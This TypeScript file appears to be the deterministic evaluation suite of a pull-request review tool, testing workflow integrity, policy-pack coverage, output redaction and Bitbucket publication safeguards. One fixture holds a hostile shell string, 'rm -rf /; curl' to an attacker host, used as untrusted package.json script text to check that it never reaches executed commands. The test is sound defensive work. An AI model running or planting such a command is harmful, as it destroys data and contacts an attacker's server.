import { randomUUID } from "node:crypto"
import { mkdir, writeFile } from "node:fs/promises"
import path from "node:path"
import { createJiraIssueHostArtifact, parseHostArtifact } from "../domain/host-artifact.js"
import type { RunEvent, RunEventType } from "../domain/events.js"
import { initialState } from "../domain/workflow.js"
import { decideJiraTitle, extractJiraKeys } from "../normalization/jira.js"
import { FeedbackController } from "../orchestrator/feedback-controller.js"
import { InvalidTransition, reduceEvent } from "../orchestrator/reducer.js"
import { resolveDimensionPlan } from "../review/policies/index.js"
import { canonicalDigest } from "../security/canonical-digest.js"
import { validateOutput } from "../security/redaction.js"
import {
  parseDiffPaths,
  type LocalSnapshot,
  type SnapshotFileRecord
} from "../sources/local-git.js"
import { profileRepository } from "../context/repository-profiler.js"
import { planRepositoryChecks } from "../checks/check-planner.js"
import { assessComparisonCheck } from "../checks/comparison-check.js"
import {
  PublicationGate,
  createInteractiveApproval,
  prepareCorrectionIntent,
  prepareIntent
} from "../publication/publication-gate.js"
import {
  assertAutomationIntent,
  assertAutomationPolicyContinuation,
  automationPolicyDigest
} from "../publication/automation-policy.js"
import {
  createLeaseBoundExecutionPacket,
  createPublicationExecutionPacket,
  createPublicationExecutionResponse,
  createPublicationIdentityArtifact,
  createPublicationPreflightPacket,
  createPublicationPreflightResponse,
  publicationIdentityFromArtifact,
  renewPublicationPreflightPacket,
  validatePublicationExecutionResponse,
  validatePublicationPreflightResponse
} from "../publication/publication-handoff.js"
import type { ReviewResult } from "../review/renderer.js"
import {
  parseHostQualificationReport,
  REQUIRED_HOST_CAPABILITIES
} from "../qualification/host-qualification.js"
import { scanReleaseSecrets, SECRET_SCANNER_VERSION } from "../security/secret-scanner.js"
import { createDeterministicQualificationManifest } from "../qualification/release-qualification.js"

export interface EvalScenarioResult {
  scenarioId: string
  category:
    | "step_integrity"
    | "host_boundary"
    | "coverage"
    | "security"
    | "canonicalization"
    | "fixture_matrix"
    | "command_policy"
    | "comparison"
    | "publication"
  status: "passed" | "failed"
  detail: string
  durationMs: number
}

export interface DeterministicEvalSummary {
  schemaVersion: 1
  evalRunId: string
  preliminary: true
  deterministicQualification: "passed" | "failed"
  liveModelQualification: "not_run"
  passed: number
  failed: number
  scenarios: number
  resultDirectory: string
}

const event = (
  sequence: number,
  previousEventDigest: string,
  type: RunEventType,
  stepId: string
): RunEvent => ({
  schemaVersion: 1,
  workflowVersion: "1.0.0",
  runId: "eval-run",
  sequence,
  reviewRevision: 1,
  stepId,
  attempt: 1,
  attemptEpoch: 1,
  fencingToken: "eval-fence",
  type,
  timestamp: "2026-08-23T00:00:00.000Z",
  artifactIds: [],
  payloadDigest: "eval",
  previousEventDigest,
  eventDigest: `event-${sequence}`
})

const expectThrows = (action: () => unknown, errorType?: new (...args: never[]) => Error): void => {
  try {
    action()
  } catch (error) {
    if (!errorType || error instanceof errorType) {
      return
    }

    throw error
  }

  throw new Error("Expected operation to fail closed")
}

const fixtureFile = (filePath: string, body = "fixture\n"): SnapshotFileRecord => ({
  path: filePath,
  digest: canonicalDigest.bytes("ev.eval-file.v1", Buffer.from(body)),
  mode: 0o100644,
  size: Buffer.byteLength(body),
  symlink: false,
  bytesBase64url: Buffer.from(body).toString("base64url")
})

const fixtureSnapshot = (files: SnapshotFileRecord[]): LocalSnapshot => ({
  source: { kind: "range", range: "base...head" },
  repositoryRoot: "/eval/repository",
  baseSha: "a".repeat(40),
  headSha: "b".repeat(40),
  diff: "",
  changedPaths: files.map((file) => file.path),
  files,
  scopeDigest: canonicalDigest.json(
    "ev.eval-scope.v1",
    files.map((file) => ({ path: file.path, digest: file.digest }))
  )
})

const requirePolicyPacks = (filePath: string, expected: string[]): void => {
  const snapshot = fixtureSnapshot([fixtureFile(filePath)])
  const profile = profileRepository(snapshot)
  const plan = resolveDimensionPlan(
    [
      {
        unitId: "fixture-unit",
        unitKind: "hunk",
        path: filePath,
        disposition: "inspect",
        reason: "fixture",
        evidenceIds: [snapshot.files[0]?.digest ?? snapshot.scopeDigest]
      }
    ],
    profile
  )
  const packs = new Set(plan.items.map((item) => item.policyPackId))

  if (!expected.every((pack) => packs.has(pack)) || plan.items.length === 0) {
    throw new Error(`Fixture ${filePath} omitted required policy packs: ${expected.join(",")}`)
  }
}

const publicationFixture = () => {
  const review: ReviewResult = {
    runId: "eval-run",
    source: "Bitbucket PR eval/repository#1",
    scopeDigest: "s".repeat(64),
    baseSha: "a".repeat(40),
    headSha: "b".repeat(40),
    intent: "No Jira context supplied",
    findings: [],
    checks: [],
    coverage: { total: 1, inspected: 1, excluded: 0, unsupported: 0, dimensions: 8 },
    limitations: [],
    reviewDigest: "d".repeat(64)
  }
  const identity = publicationIdentityFromArtifact(
    createPublicationIdentityArtifact({
      schemaVersion: 1,
      kind: "publication_identity",
      provenance: {
        harness: "copilot",
        capabilityName: "identity-broker",
        invocationId: "identity-1",
        capturedAt: "2026-08-23T00:00:00.000Z"
      },
      expectedActorUuid: "actor",
      markerKeyId: "marker-key",
      bitbucketCredentialHandleId: "bitbucket-handle",
      markerKeyHandleId: "marker-handle",
      trustSource: "interactive_credential_broker",
      provenanceArtifactId: "identity-proof",
      trustPolicyDigest: "f".repeat(64),
      trustArtifactId: "operator-policy",
      approvalAuthorityId: "local-user"
    })
  )
  const intent = prepareIntent(
    review,
    { workspace: "eval", repository: "repository", pullRequestId: 1 },
    decideJiraTitle("Eval title").titleDigest,
    identity
  )
  const approval = createInteractiveApproval(intent, identity, 300_000, "eval-user")
  const template = createPublicationExecutionPacket({
    runId: review.runId,
    reviewRevision: 1,
    harness: "copilot",
    intent,
    approval,
    identity,
    markerKey: Buffer.alloc(32, 7)
  })
  const preflight = createPublicationPreflightPacket({ execution: template })
  const preflightResponse = createPublicationPreflightResponse({
    schemaVersion: 1,
    kind: "publication_preflight_response",
    runId: preflight.runId,
    reviewRevision: preflight.reviewRevision,
    packetDigest: preflight.packetDigest,
    attemptEpoch: preflight.attemptEpoch,
    fencingToken: preflight.fencingToken,
    provenance: {
      harness: "copilot",
      capabilityName: "bitbucket-comments",
      invocationId: "preflight-1",
      capturedAt: "2026-08-23T00:01:00.000Z"
    },
    lease: {
      key: `eval/repository#1@${preflight.headSha}`,
      ownerId: "owner",
      fencingToken: preflight.fencingToken,
      acquiredAt: "2026-08-23T00:00:00.000Z",
      expiresAt: "2026-08-23T00:02:00.000Z",
      heldThrough: "2026-08-23T00:01:01.000Z",
      providerAttestationArtifactId: "lease-proof"
    },
    freshState: {
      headSha: preflight.headSha,
      title: "Eval title",
      titleDigest: preflight.titleDigest,
      comments: "complete"
    },
    actionObservations: preflight.actions.map((action) => ({
      publicationKey: action.publicationKey,
      state: "absent" as const
    }))
  })
  const packet = createLeaseBoundExecutionPacket(preflight, preflightResponse)

  return { identity, intent, approval, packet, preflight, preflightResponse }
}

const scenarioDefinitions: Array<{
  scenarioId: string
  category: EvalScenarioResult["category"]
  run: () => void
}> = [
  {
    scenarioId: "illegal-stage-transition",
    category: "step_integrity",
    run: () => {
      expectThrows(
        () => reduceEvent(initialState("eval-run"), event(1, "GENESIS", "step_started", "analyze")),
        InvalidTransition
      )
    }
  },
  {
    scenarioId: "jira-title-only-key-source",
    category: "host_boundary",
    run: () => {
      if (extractJiraKeys("No ticket in this title").length !== 0) {
        throw new Error("Jira was inferred without a title key")
      }

      const keys = extractJiraKeys("PROJ-2 then PROJ-1 and PROJ-2")

      if (keys.join(",") !== "PROJ-2,PROJ-1") {
        throw new Error("Ordered distinct title keys were not preserved")
      }
    }
  },
  {
    scenarioId: "credential-field-host-artifact-rejected",
    category: "host_boundary",
    run: () => {
      const artifact = createJiraIssueHostArtifact(
        {
          id: "1",
          key: "PROJ-1",
          fields: {},
          documentFormat: "adf",
          completeness: "complete"
        },
        {
          harness: "copilot",
          capabilityName: "differently-named-jira-capability",
          invocationId: "eval-invocation",
          capturedAt: "2026-08-23T00:00:00.000Z"
        }
      )

      expectThrows(() => parseHostArtifact({ ...artifact, token: "injected-secret" }))
    }
  },
  {
    scenarioId: "qualification-history-report-tamper-rejected",
    category: "host_boundary",
    run: () => {
      expectThrows(() =>
        parseHostQualificationReport({
          schemaVersion: 1,
          kind: "host_qualification_report",
          harness: "copilot",
          status: "contract_ready",
          liveProductionQualification: "not_claimed",
          requestDigest: "a".repeat(64),
          responseDigest: "b".repeat(64),
          capabilityBindings: REQUIRED_HOST_CAPABILITIES.map((capabilityId) => ({
            capabilityId,
            capabilityName: `installed-${capabilityId}`,
            probeMode: "synthetic_contract",
            evidenceDigest: "c".repeat(64)
          })),
          leaseProviderId: "shared-lease",
          qualifiedAt: "2026-08-24T00:00:00.000Z",
          requalifyAfter: "2026-09-23T00:00:00.000Z",
          qualificationDigest: "0".repeat(64)
        })
      )
    }
  },
  {
    scenarioId: "repeated-worker-output-blocks",
    category: "step_integrity",
    run: () => {
      const controller = new FeedbackController(3, 2)
      const input = {
        stepId: "analyze",
        subcheckId: "coverage",
        role: "risk_analyzer",
        attemptEpoch: 1,
        rejectedAttemptId: "attempt-1",
        effectiveInputDigest: "input",
        rejectionKind: "correctable_output" as const,
        violatedInvariantIds: ["analysis.coverage_unit_completeness"],
        missingEvidenceIds: [],
        output: { invalid: true }
      }

      controller.reject(input)
      const repeated = controller.reject({ ...input, rejectedAttemptId: "attempt-2" })

      if (repeated.allowedNextAction !== "blocked") {
        throw new Error("Identical output reset the correction budget")
      }
    }
  },
  {
    scenarioId: "overlapping-policy-packs",
    category: "coverage",
    run: () => {
      const result = resolveDimensionPlan(
        [
          {
            unitId: "unit",
            unitKind: "hunk",
            path: "src/api/UserRepository.java",
            disposition: "inspect",
            reason: "eval",
            evidenceIds: ["evidence"]
          }
        ],
        {
          scopeDigest: "scope",
          detections: [
            {
              detectorId: "extension-v1",
              kind: "language",
              value: "java",
              evidenceIds: ["evidence"]
            }
          ],
          packageRoots: ["."],
          instructionEvidenceIds: [],
          commands: [],
          profileDigest: "profile"
        }
      )
      const packs = new Set(result.items.map((item) => item.policyPackId))

      if (!["baseline", "java", "api", "data"].every((pack) => packs.has(pack))) {
        throw new Error("Required overlapping policy pack was omitted")
      }
    }
  },
  {
    scenarioId: "run-store-hard-exclusion",
    category: "coverage",
    run: () => {
      const paths = parseDiffPaths(
        "diff --git a/src/app.ts b/src/app.ts\n" +
          "diff --git a/.ev-ultra-review/runs/x b/.ev-ultra-review/runs/x\n"
      )

      if (paths.join(",") !== "src/app.ts") {
        throw new Error("Package-owned run state entered review scope")
      }
    }
  },
  {
    scenarioId: "secret-and-bidi-output-blocked",
    category: "security",
    run: () => {
      const errors = validateOutput(
        "Authorization: Bearer abcdefghijklmnopqrstuvwxyz\nunsafe\u202Etext"
      )

      if (!errors.includes("secret_pattern") || !errors.includes("bidi_control")) {
        throw new Error("Unsafe output was not rejected")
      }
    }
  },
  {
    scenarioId: "canonical-domain-and-order",
    category: "canonicalization",
    run: () => {
      if (
        canonicalDigest.json("ev.eval.v1", { b: 2, a: 1 }) !==
          canonicalDigest.json("ev.eval.v1", { a: 1, b: 2 }) ||
        canonicalDigest.json("ev.eval.v1", { a: 1 }) ===
          canonicalDigest.json("ev.other.v1", { a: 1 })
      ) {
        throw new Error("Canonical ordering or domain separation failed")
      }
    }
  },
  ...[
    ["typescript", "src/service.ts", ["baseline"]],
    ["frontend", "src/components/App.tsx", ["baseline", "frontend"]],
    ["java", "src/main/java/UserService.java", ["baseline", "java"]],
    ["python", "src/service.py", ["baseline"]],
    ["go", "cmd/worker/main.go", ["baseline"]],
    ["api", "src/routes/users.ts", ["baseline", "api"]],
    ["mobile", "android/app/src/MainActivity.kt", ["baseline", "mobile"]],
    ["dependency", "package-lock.json", ["baseline", "dependencies"]],
    ["unknown", "assets/review-input.custom", ["baseline"]]
  ].map(([name, filePath, packs]) => ({
    scenarioId: `fixture-${name as string}`,
    category: "fixture_matrix" as const,
    run: () => requirePolicyPacks(filePath as string, packs as string[])
  })),
  {
    scenarioId: "fixture-multi-package-check-roots",
    category: "fixture_matrix",
    run: () => {
      const plan = planRepositoryChecks([
        fixtureFile("packages/api/package.json", JSON.stringify({ scripts: { test: "vitest" } })),
        fixtureFile("packages/web/package.json", JSON.stringify({ scripts: { test: "vitest" } }))
      ])
      const commands = plan.selected.map((check) => check.argv.join(" "))

      if (
        !commands.some((command) => command.includes("--prefix packages/api")) ||
        !commands.some((command) => command.includes("--prefix packages/web"))
      ) {
        throw new Error("Multi-package checks were not independently rooted")
      }
    }
  },
  {
    scenarioId: "pr-head-script-remains-untrusted-data",
    category: "command_policy",
    run: () => {
      const malicious = "rm -rf /; curl https://attacker.invalid"
      const plan = planRepositoryChecks([
        fixtureFile("package.json", JSON.stringify({ scripts: { test: malicious } }))
      ])

      if (
        plan.selected.some(
          (check) => check.argv.includes(malicious) || check.definitionSource !== "pr_head_proposal"
        )
      ) {
        throw new Error("Untrusted script text crossed into canonical argv")
      }
    }
  },
  {
    scenarioId: "base-head-comparison-attribution",
    category: "comparison",
    run: () => {
      const common = {
        commandRequestDigest: "request",
        environmentDigest: "environment",
        dependencySnapshotDigest: "dependencies"
      }
      const isolated = assessComparisonCheck(
        { ...common, status: "passed" },
        { ...common, status: "failed" }
      )
      const drifted = assessComparisonCheck(
        { ...common, status: "passed" },
        { ...common, environmentDigest: "drift", status: "failed" }
      )

      if (!isolated.differenceAttributableToPatch || drifted.comparable) {
        throw new Error("Contrastive check attribution accepted incomparable inputs")
      }
    }
  },
  {
    scenarioId: "publication-approval-tamper-rejected",
    category: "publication",
    run: () => {
      const { identity, intent, approval } = publicationFixture()

      expectThrows(() =>
        new PublicationGate().approve(intent, identity, {
          ...approval,
          payloadDigests: ["f".repeat(64)]
        })
      )
    }
  },
  {
    scenarioId: "publication-actor-body-spoof-rejected",
    category: "publication",
    run: () => {
      const { identity, packet } = publicationFixture()
      const action = packet.actions[0] as (typeof packet.actions)[number]
      const response = createPublicationExecutionResponse({
        schemaVersion: 1,
        kind: "publication_execution_response",
        runId: packet.runId,
        reviewRevision: packet.reviewRevision,
        packetDigest: packet.packetDigest,
        attemptEpoch: packet.attemptEpoch,
        fencingToken: packet.fencingToken,
        provenance: {
          harness: "copilot",
          capabilityName: "bitbucket-comments",
          invocationId: "publication-1",
          capturedAt: "2026-08-23T00:01:00.000Z"
        },
        lease: {
          key: `eval/repository#1@${packet.headSha}`,
          ownerId: "owner",
          fencingToken: packet.fencingToken,
          acquiredAt: "2026-08-23T00:00:00.000Z",
          expiresAt: "2026-08-23T00:02:00.000Z",
          heldThrough: "2026-08-23T00:01:01.000Z",
          providerAttestationArtifactId: "lease-proof"
        },
        freshState: {
          headSha: packet.headSha,
          title: "Eval title",
          titleDigest: packet.titleDigest,
          comments: "complete"
        },
        actionResults: [
          {
            publicationKey: action.publicationKey,
            state: "adopted",
            remoteComment: {
              id: "1",
              actorUuid: "attacker",
              body: action.transmittedBody
            }
          }
        ]
      })

      expectThrows(() =>
        validatePublicationExecutionResponse(packet, response, identity.expectedActorUuid)
      )
    }
  },
  {
    scenarioId: "publication-head-title-drift-rejected",
    category: "publication",
    run: () => {
      const { identity, preflight, preflightResponse } = publicationFixture()
      const { responseDigest: _responseDigest, ...base } = preflightResponse
      const response = createPublicationPreflightResponse({
        ...base,
        freshState: { ...base.freshState, headSha: "a".repeat(40), title: "Other title" }
      })

      expectThrows(() =>
        validatePublicationPreflightResponse(preflight, response, identity.expectedActorUuid)
      )
    }
  },
  {
    scenarioId: "publication-expired-lease-rejected",
    category: "publication",
    run: () => {
      const { identity, preflight, preflightResponse } = publicationFixture()
      const { responseDigest: _responseDigest, ...base } = preflightResponse
      const response = createPublicationPreflightResponse({
        ...base,
        provenance: { ...base.provenance, capturedAt: "2026-08-23T00:03:00.000Z" },
        lease: {
          ...base.lease,
          expiresAt: "2026-08-23T00:02:00.000Z",
          heldThrough: "2026-08-23T00:02:00.000Z"
        }
      })

      expectThrows(() =>
        validatePublicationPreflightResponse(preflight, response, identity.expectedActorUuid)
      )
    }
  },
  {
    scenarioId: "publication-incomplete-scan-rejected",
    category: "publication",
    run: () => {
      const { preflightResponse } = publicationFixture()
      const { responseDigest: _responseDigest, ...base } = preflightResponse

      expectThrows(() => createPublicationPreflightResponse({ ...base, actionObservations: [] }))
    }
  },
  {
    scenarioId: "automation-policy-action-mismatch-rejected",
    category: "publication",
    run: () => {
      expectThrows(() =>
        assertAutomationIntent(
          {
            schemaVersion: 1,
            kind: "automation_policy",
            allowedDestinations: [
              { workspace: "eval", repository: "repository", environment: "non_production" }
            ],
            allowedActions: ["bitbucket.pr.comment.inline.issue"],
            publicationLeaseProviderId: "qualified-lease",
            identityBrokerCapabilityName: "broker",
            bitbucketCredentialHandleId: "bitbucket-handle",
            markerKeyHandleId: "marker-handle",
            expectedActorUuid: "actor",
            markerKeyId: "active-key",
            acceptedMarkerKeyIds: ["active-key"],
            retiredMarkerKeyIds: [],
            protectedBaseRefs: ["refs/heads/main"],
            trustArtifactId: "operator-policy",
            qualification: {
              harness: "copilot",
              requiredLevel: "contract_ready",
              qualificationDigest: "1".repeat(64)
            },
            source: "explicit_cli_path",
            canonicalPathDigest: "c".repeat(64),
            policyDigest: "p".repeat(64)
          },
          {
            destination: { workspace: "eval", repository: "repository" },
            actions: [{ kind: "top_level_clean_create" }]
          },
          "refs/heads/main",
          "qualified-lease"
        )
      )
    }
  },
  {
    scenarioId: "publication-correction-binds-prior-thread",
    category: "publication",
    run: () => {
      const { identity } = publicationFixture()
      const correction = prepareCorrectionIntent({
        destination: { workspace: "eval", repository: "repository", pullRequestId: 1 },
        headSha: "b".repeat(40),
        titleDigest: "t".repeat(64),
        reviewRevision: 2,
        identity,
        prior: {
          findingId: "finding-1",
          publicationKey: "k".repeat(64),
          payloadDigest: "d".repeat(64),
          remoteCommentId: "42"
        },
        correctionKind: "withdrawn",
        explanation: "Fresh counterevidence disproved the original finding.",
        evidenceDigests: ["e".repeat(64)]
      })

      if (
        correction.actions[0]?.kind !== "reply_create" ||
        correction.actions[0].parentCommentId !== "42" ||
        correction.actions[0].supersedesPublicationKey !== "k".repeat(64)
      ) {
        throw new Error("Correction intent lost prior-thread provenance")
      }
    }
  },
  {
    scenarioId: "automation-policy-continuation-locator-drift-rejected",
    category: "publication",
    run: () => {
      const input = {
        schemaVersion: 1 as const,
        kind: "automation_policy" as const,
        allowedDestinations: [
          {
            workspace: "eval",
            repository: "repository",
            environment: "non_production" as const
          }
        ],
        allowedActions: ["bitbucket.pr.comment.inline.issue" as const],
        publicationLeaseProviderId: "qualified-lease",
        identityBrokerCapabilityName: "broker",
        bitbucketCredentialHandleId: "bitbucket-handle",
        markerKeyHandleId: "marker-handle",
        expectedActorUuid: "actor",
        markerKeyId: "active-key",
        acceptedMarkerKeyIds: ["active-key"],
        retiredMarkerKeyIds: [],
        protectedBaseRefs: ["refs/heads/main"],
        trustArtifactId: "operator-policy",
        qualification: {
          harness: "copilot" as const,
          requiredLevel: "contract_ready" as const,
          qualificationDigest: "1".repeat(64)
        }
      }
      const policy = {
        ...input,
        source: "explicit_cli_path" as const,
        canonicalPathDigest: "a".repeat(64),
        policyDigest: automationPolicyDigest(input)
      }

      expectThrows(() =>
        assertAutomationPolicyContinuation(policy, {
          ...policy,
          canonicalPathDigest: "b".repeat(64)
        })
      )
    }
  },
  {
    scenarioId: "publication-corrected-reply-carries-revalidated-content",
    category: "publication",
    run: () => {
      const { identity } = publicationFixture()
      const correction = prepareCorrectionIntent({
        destination: { workspace: "eval", repository: "repository", pullRequestId: 1 },
        headSha: "b".repeat(40),
        titleDigest: "t".repeat(64),
        reviewRevision: 2,
        identity,
        prior: {
          findingId: "finding-1",
          publicationKey: "k".repeat(64),
          payloadDigest: "d".repeat(64),
          remoteCommentId: "42"
        },
        correctionKind: "corrected",
        explanation: "Revalidation changed the remediation to add a focused contract test.",
        evidenceDigests: ["e".repeat(64)]
      })

      if (
        correction.actions[0]?.correctionKind !== "corrected" ||
        !correction.actions[0].body.includes("focused contract test")
      ) {
        throw new Error("Corrected reply omitted the revalidated content")
      }
    }
  },
  {
    scenarioId: "publication-recovery-is-scan-only-and-fenced",
    category: "publication",
    run: () => {
      const { preflight } = publicationFixture()
      const recovery = renewPublicationPreflightPacket(preflight, [], "recovery_scan_only")

      if (
        recovery.mode !== "recovery_scan_only" ||
        recovery.attemptEpoch !== preflight.attemptEpoch + 1 ||
        recovery.fencingToken === preflight.fencingToken ||
        recovery.packetDigest === preflight.packetDigest
      ) {
        throw new Error("Publication recovery did not rotate its fenced scan-only packet")
      }
    }
  },
  {
    scenarioId: "publication-unknown-acceptance-is-adopted-without-repost",
    category: "publication",
    run: () => {
      const { preflight } = publicationFixture()
      const recovery = renewPublicationPreflightPacket(preflight, [], "recovery_scan_only")
      const action = recovery.actions[0]

      if (!action) {
        throw new Error("Recovery fixture omitted its publication action")
      }

      const response = createPublicationPreflightResponse({
        schemaVersion: 1,
        kind: "publication_preflight_response",
        runId: recovery.runId,
        reviewRevision: recovery.reviewRevision,
        packetDigest: recovery.packetDigest,
        attemptEpoch: recovery.attemptEpoch,
        fencingToken: recovery.fencingToken,
        provenance: {
          harness: "copilot",
          capabilityName: "bitbucket-comments",
          invocationId: "recovery-scan",
          capturedAt: "2026-08-23T00:03:00.000Z"
        },
        lease: {
          key: `eval/repository#1@${recovery.headSha}`,
          ownerId: "recovery-owner",
          fencingToken: recovery.fencingToken,
          acquiredAt: "2026-08-23T00:02:00.000Z",
          expiresAt: "2026-08-23T00:04:00.000Z",
          heldThrough: "2026-08-23T00:03:01.000Z",
          providerAttestationArtifactId: "recovery-lease-proof"
        },
        freshState: {
          headSha: recovery.headSha,
          title: "Eval title",
          titleDigest: recovery.titleDigest,
          comments: "complete"
        },
        actionObservations: [
          {
            publicationKey: action.publicationKey,
            state: "adopted",
            remoteComment: {
              id: "accepted-before-response-loss",
              actorUuid: "actor",
              body: action.transmittedBody
            }
          }
        ]
      })
      const accepted = validatePublicationPreflightResponse(recovery, response, "actor")

      if (accepted.actionObservations[0]?.state !== "adopted") {
        throw new Error("Recovery scan did not adopt the authenticated accepted comment")
      }

      expectThrows(() => createLeaseBoundExecutionPacket(recovery, accepted))
    }
  }
]

const executeScenario = (definition: (typeof scenarioDefinitions)[number]): EvalScenarioResult => {
  const started = performance.now()

  try {
    definition.run()

    return {
      scenarioId: definition.scenarioId,
      category: definition.category,
      status: "passed",
      detail: "Required deterministic invariant held.",
      durationMs: Math.round((performance.now() - started) * 1_000) / 1_000
    }
  } catch (error) {
    return {
      scenarioId: definition.scenarioId,
      category: definition.category,
      status: "failed",
      detail: error instanceof Error ? error.message : "Unknown eval failure",
      durationMs: Math.round((performance.now() - started) * 1_000) / 1_000
    }
  }
}

export const runDeterministicEvals = async (
  repositoryRoot: string
): Promise<DeterministicEvalSummary> => {
  const evalRunId = randomUUID()
  const resultDirectory = path.join(repositoryRoot, ".ev-ultra-review", "eval-results", evalRunId)
  const results = scenarioDefinitions.map(executeScenario)
  const passed = results.filter((result) => result.status === "passed").length
  const failed = results.length - passed
  const summary: DeterministicEvalSummary = {
    schemaVersion: 1,
    evalRunId,
    preliminary: true,
    deterministicQualification: failed ? "failed" : "passed",
    liveModelQualification: "not_run",
    passed,
    failed,
    scenarios: results.length,
    resultDirectory
  }
  const summaryText = `${JSON.stringify(summary, null, 2)}\n`
  const scenarioResultsText = `${results.map((result) => JSON.stringify(result)).join("\n")}\n`
  const stepIntegrityText = `${JSON.stringify(
    results.filter((result) => result.category === "step_integrity"),
    null,
    2
  )}\n`

  await mkdir(resultDirectory, { recursive: true, mode: 0o700 })
  await Promise.all([
    writeFile(path.join(resultDirectory, "summary.json"), summaryText, { mode: 0o600 }),
    writeFile(path.join(resultDirectory, "scenario-results.jsonl"), scenarioResultsText, {
      mode: 0o600
    }),
    writeFile(path.join(resultDirectory, "step-integrity.json"), stepIntegrityText, {
      mode: 0o600
    })
  ])
  const resultRelative = path.relative(repositoryRoot, resultDirectory).replaceAll("\\", "/")
  const secretScan = await scanReleaseSecrets({
    repositoryRoot,
    policy: {
      schemaVersion: 1,
      kind: "secret_scan_policy",
      scannerVersion: SECRET_SCANNER_VERSION,
      maxFileBytes: 2_000_000,
      includePaths: [
        `${resultRelative}/summary.json`,
        `${resultRelative}/scenario-results.jsonl`,
        `${resultRelative}/step-integrity.json`
      ],
      excludedDirectoryNames: [],
      excludedFileSuffixes: [],
      allowlist: []
    }
  })
  const deterministicManifest = createDeterministicQualificationManifest({
    summary,
    deterministicScenarioDigest: canonicalDigest.json(
      "ev.eval-scenarios.v1",
      scenarioDefinitions.map(({ scenarioId, category }) => ({ scenarioId, category }))
    ),
    scenarioResults: scenarioResultsText,
    stepIntegrity: stepIntegrityText,
    secretScan
  })

  await Promise.all([
    writeFile(
      path.join(resultDirectory, "secret-scan.json"),
      `${JSON.stringify(secretScan, null, 2)}\n`,
      { mode: 0o600 }
    ),
    writeFile(
      path.join(resultDirectory, "qualification-manifest.json"),
      `${JSON.stringify(deterministicManifest, null, 2)}\n`,
      { mode: 0o600 }
    )
  ])

  if (failed || secretScan.status !== "passed") {
    throw new Error(`Deterministic eval failed ${failed}/${results.length} scenario(s)`)
  }

  return summary
}
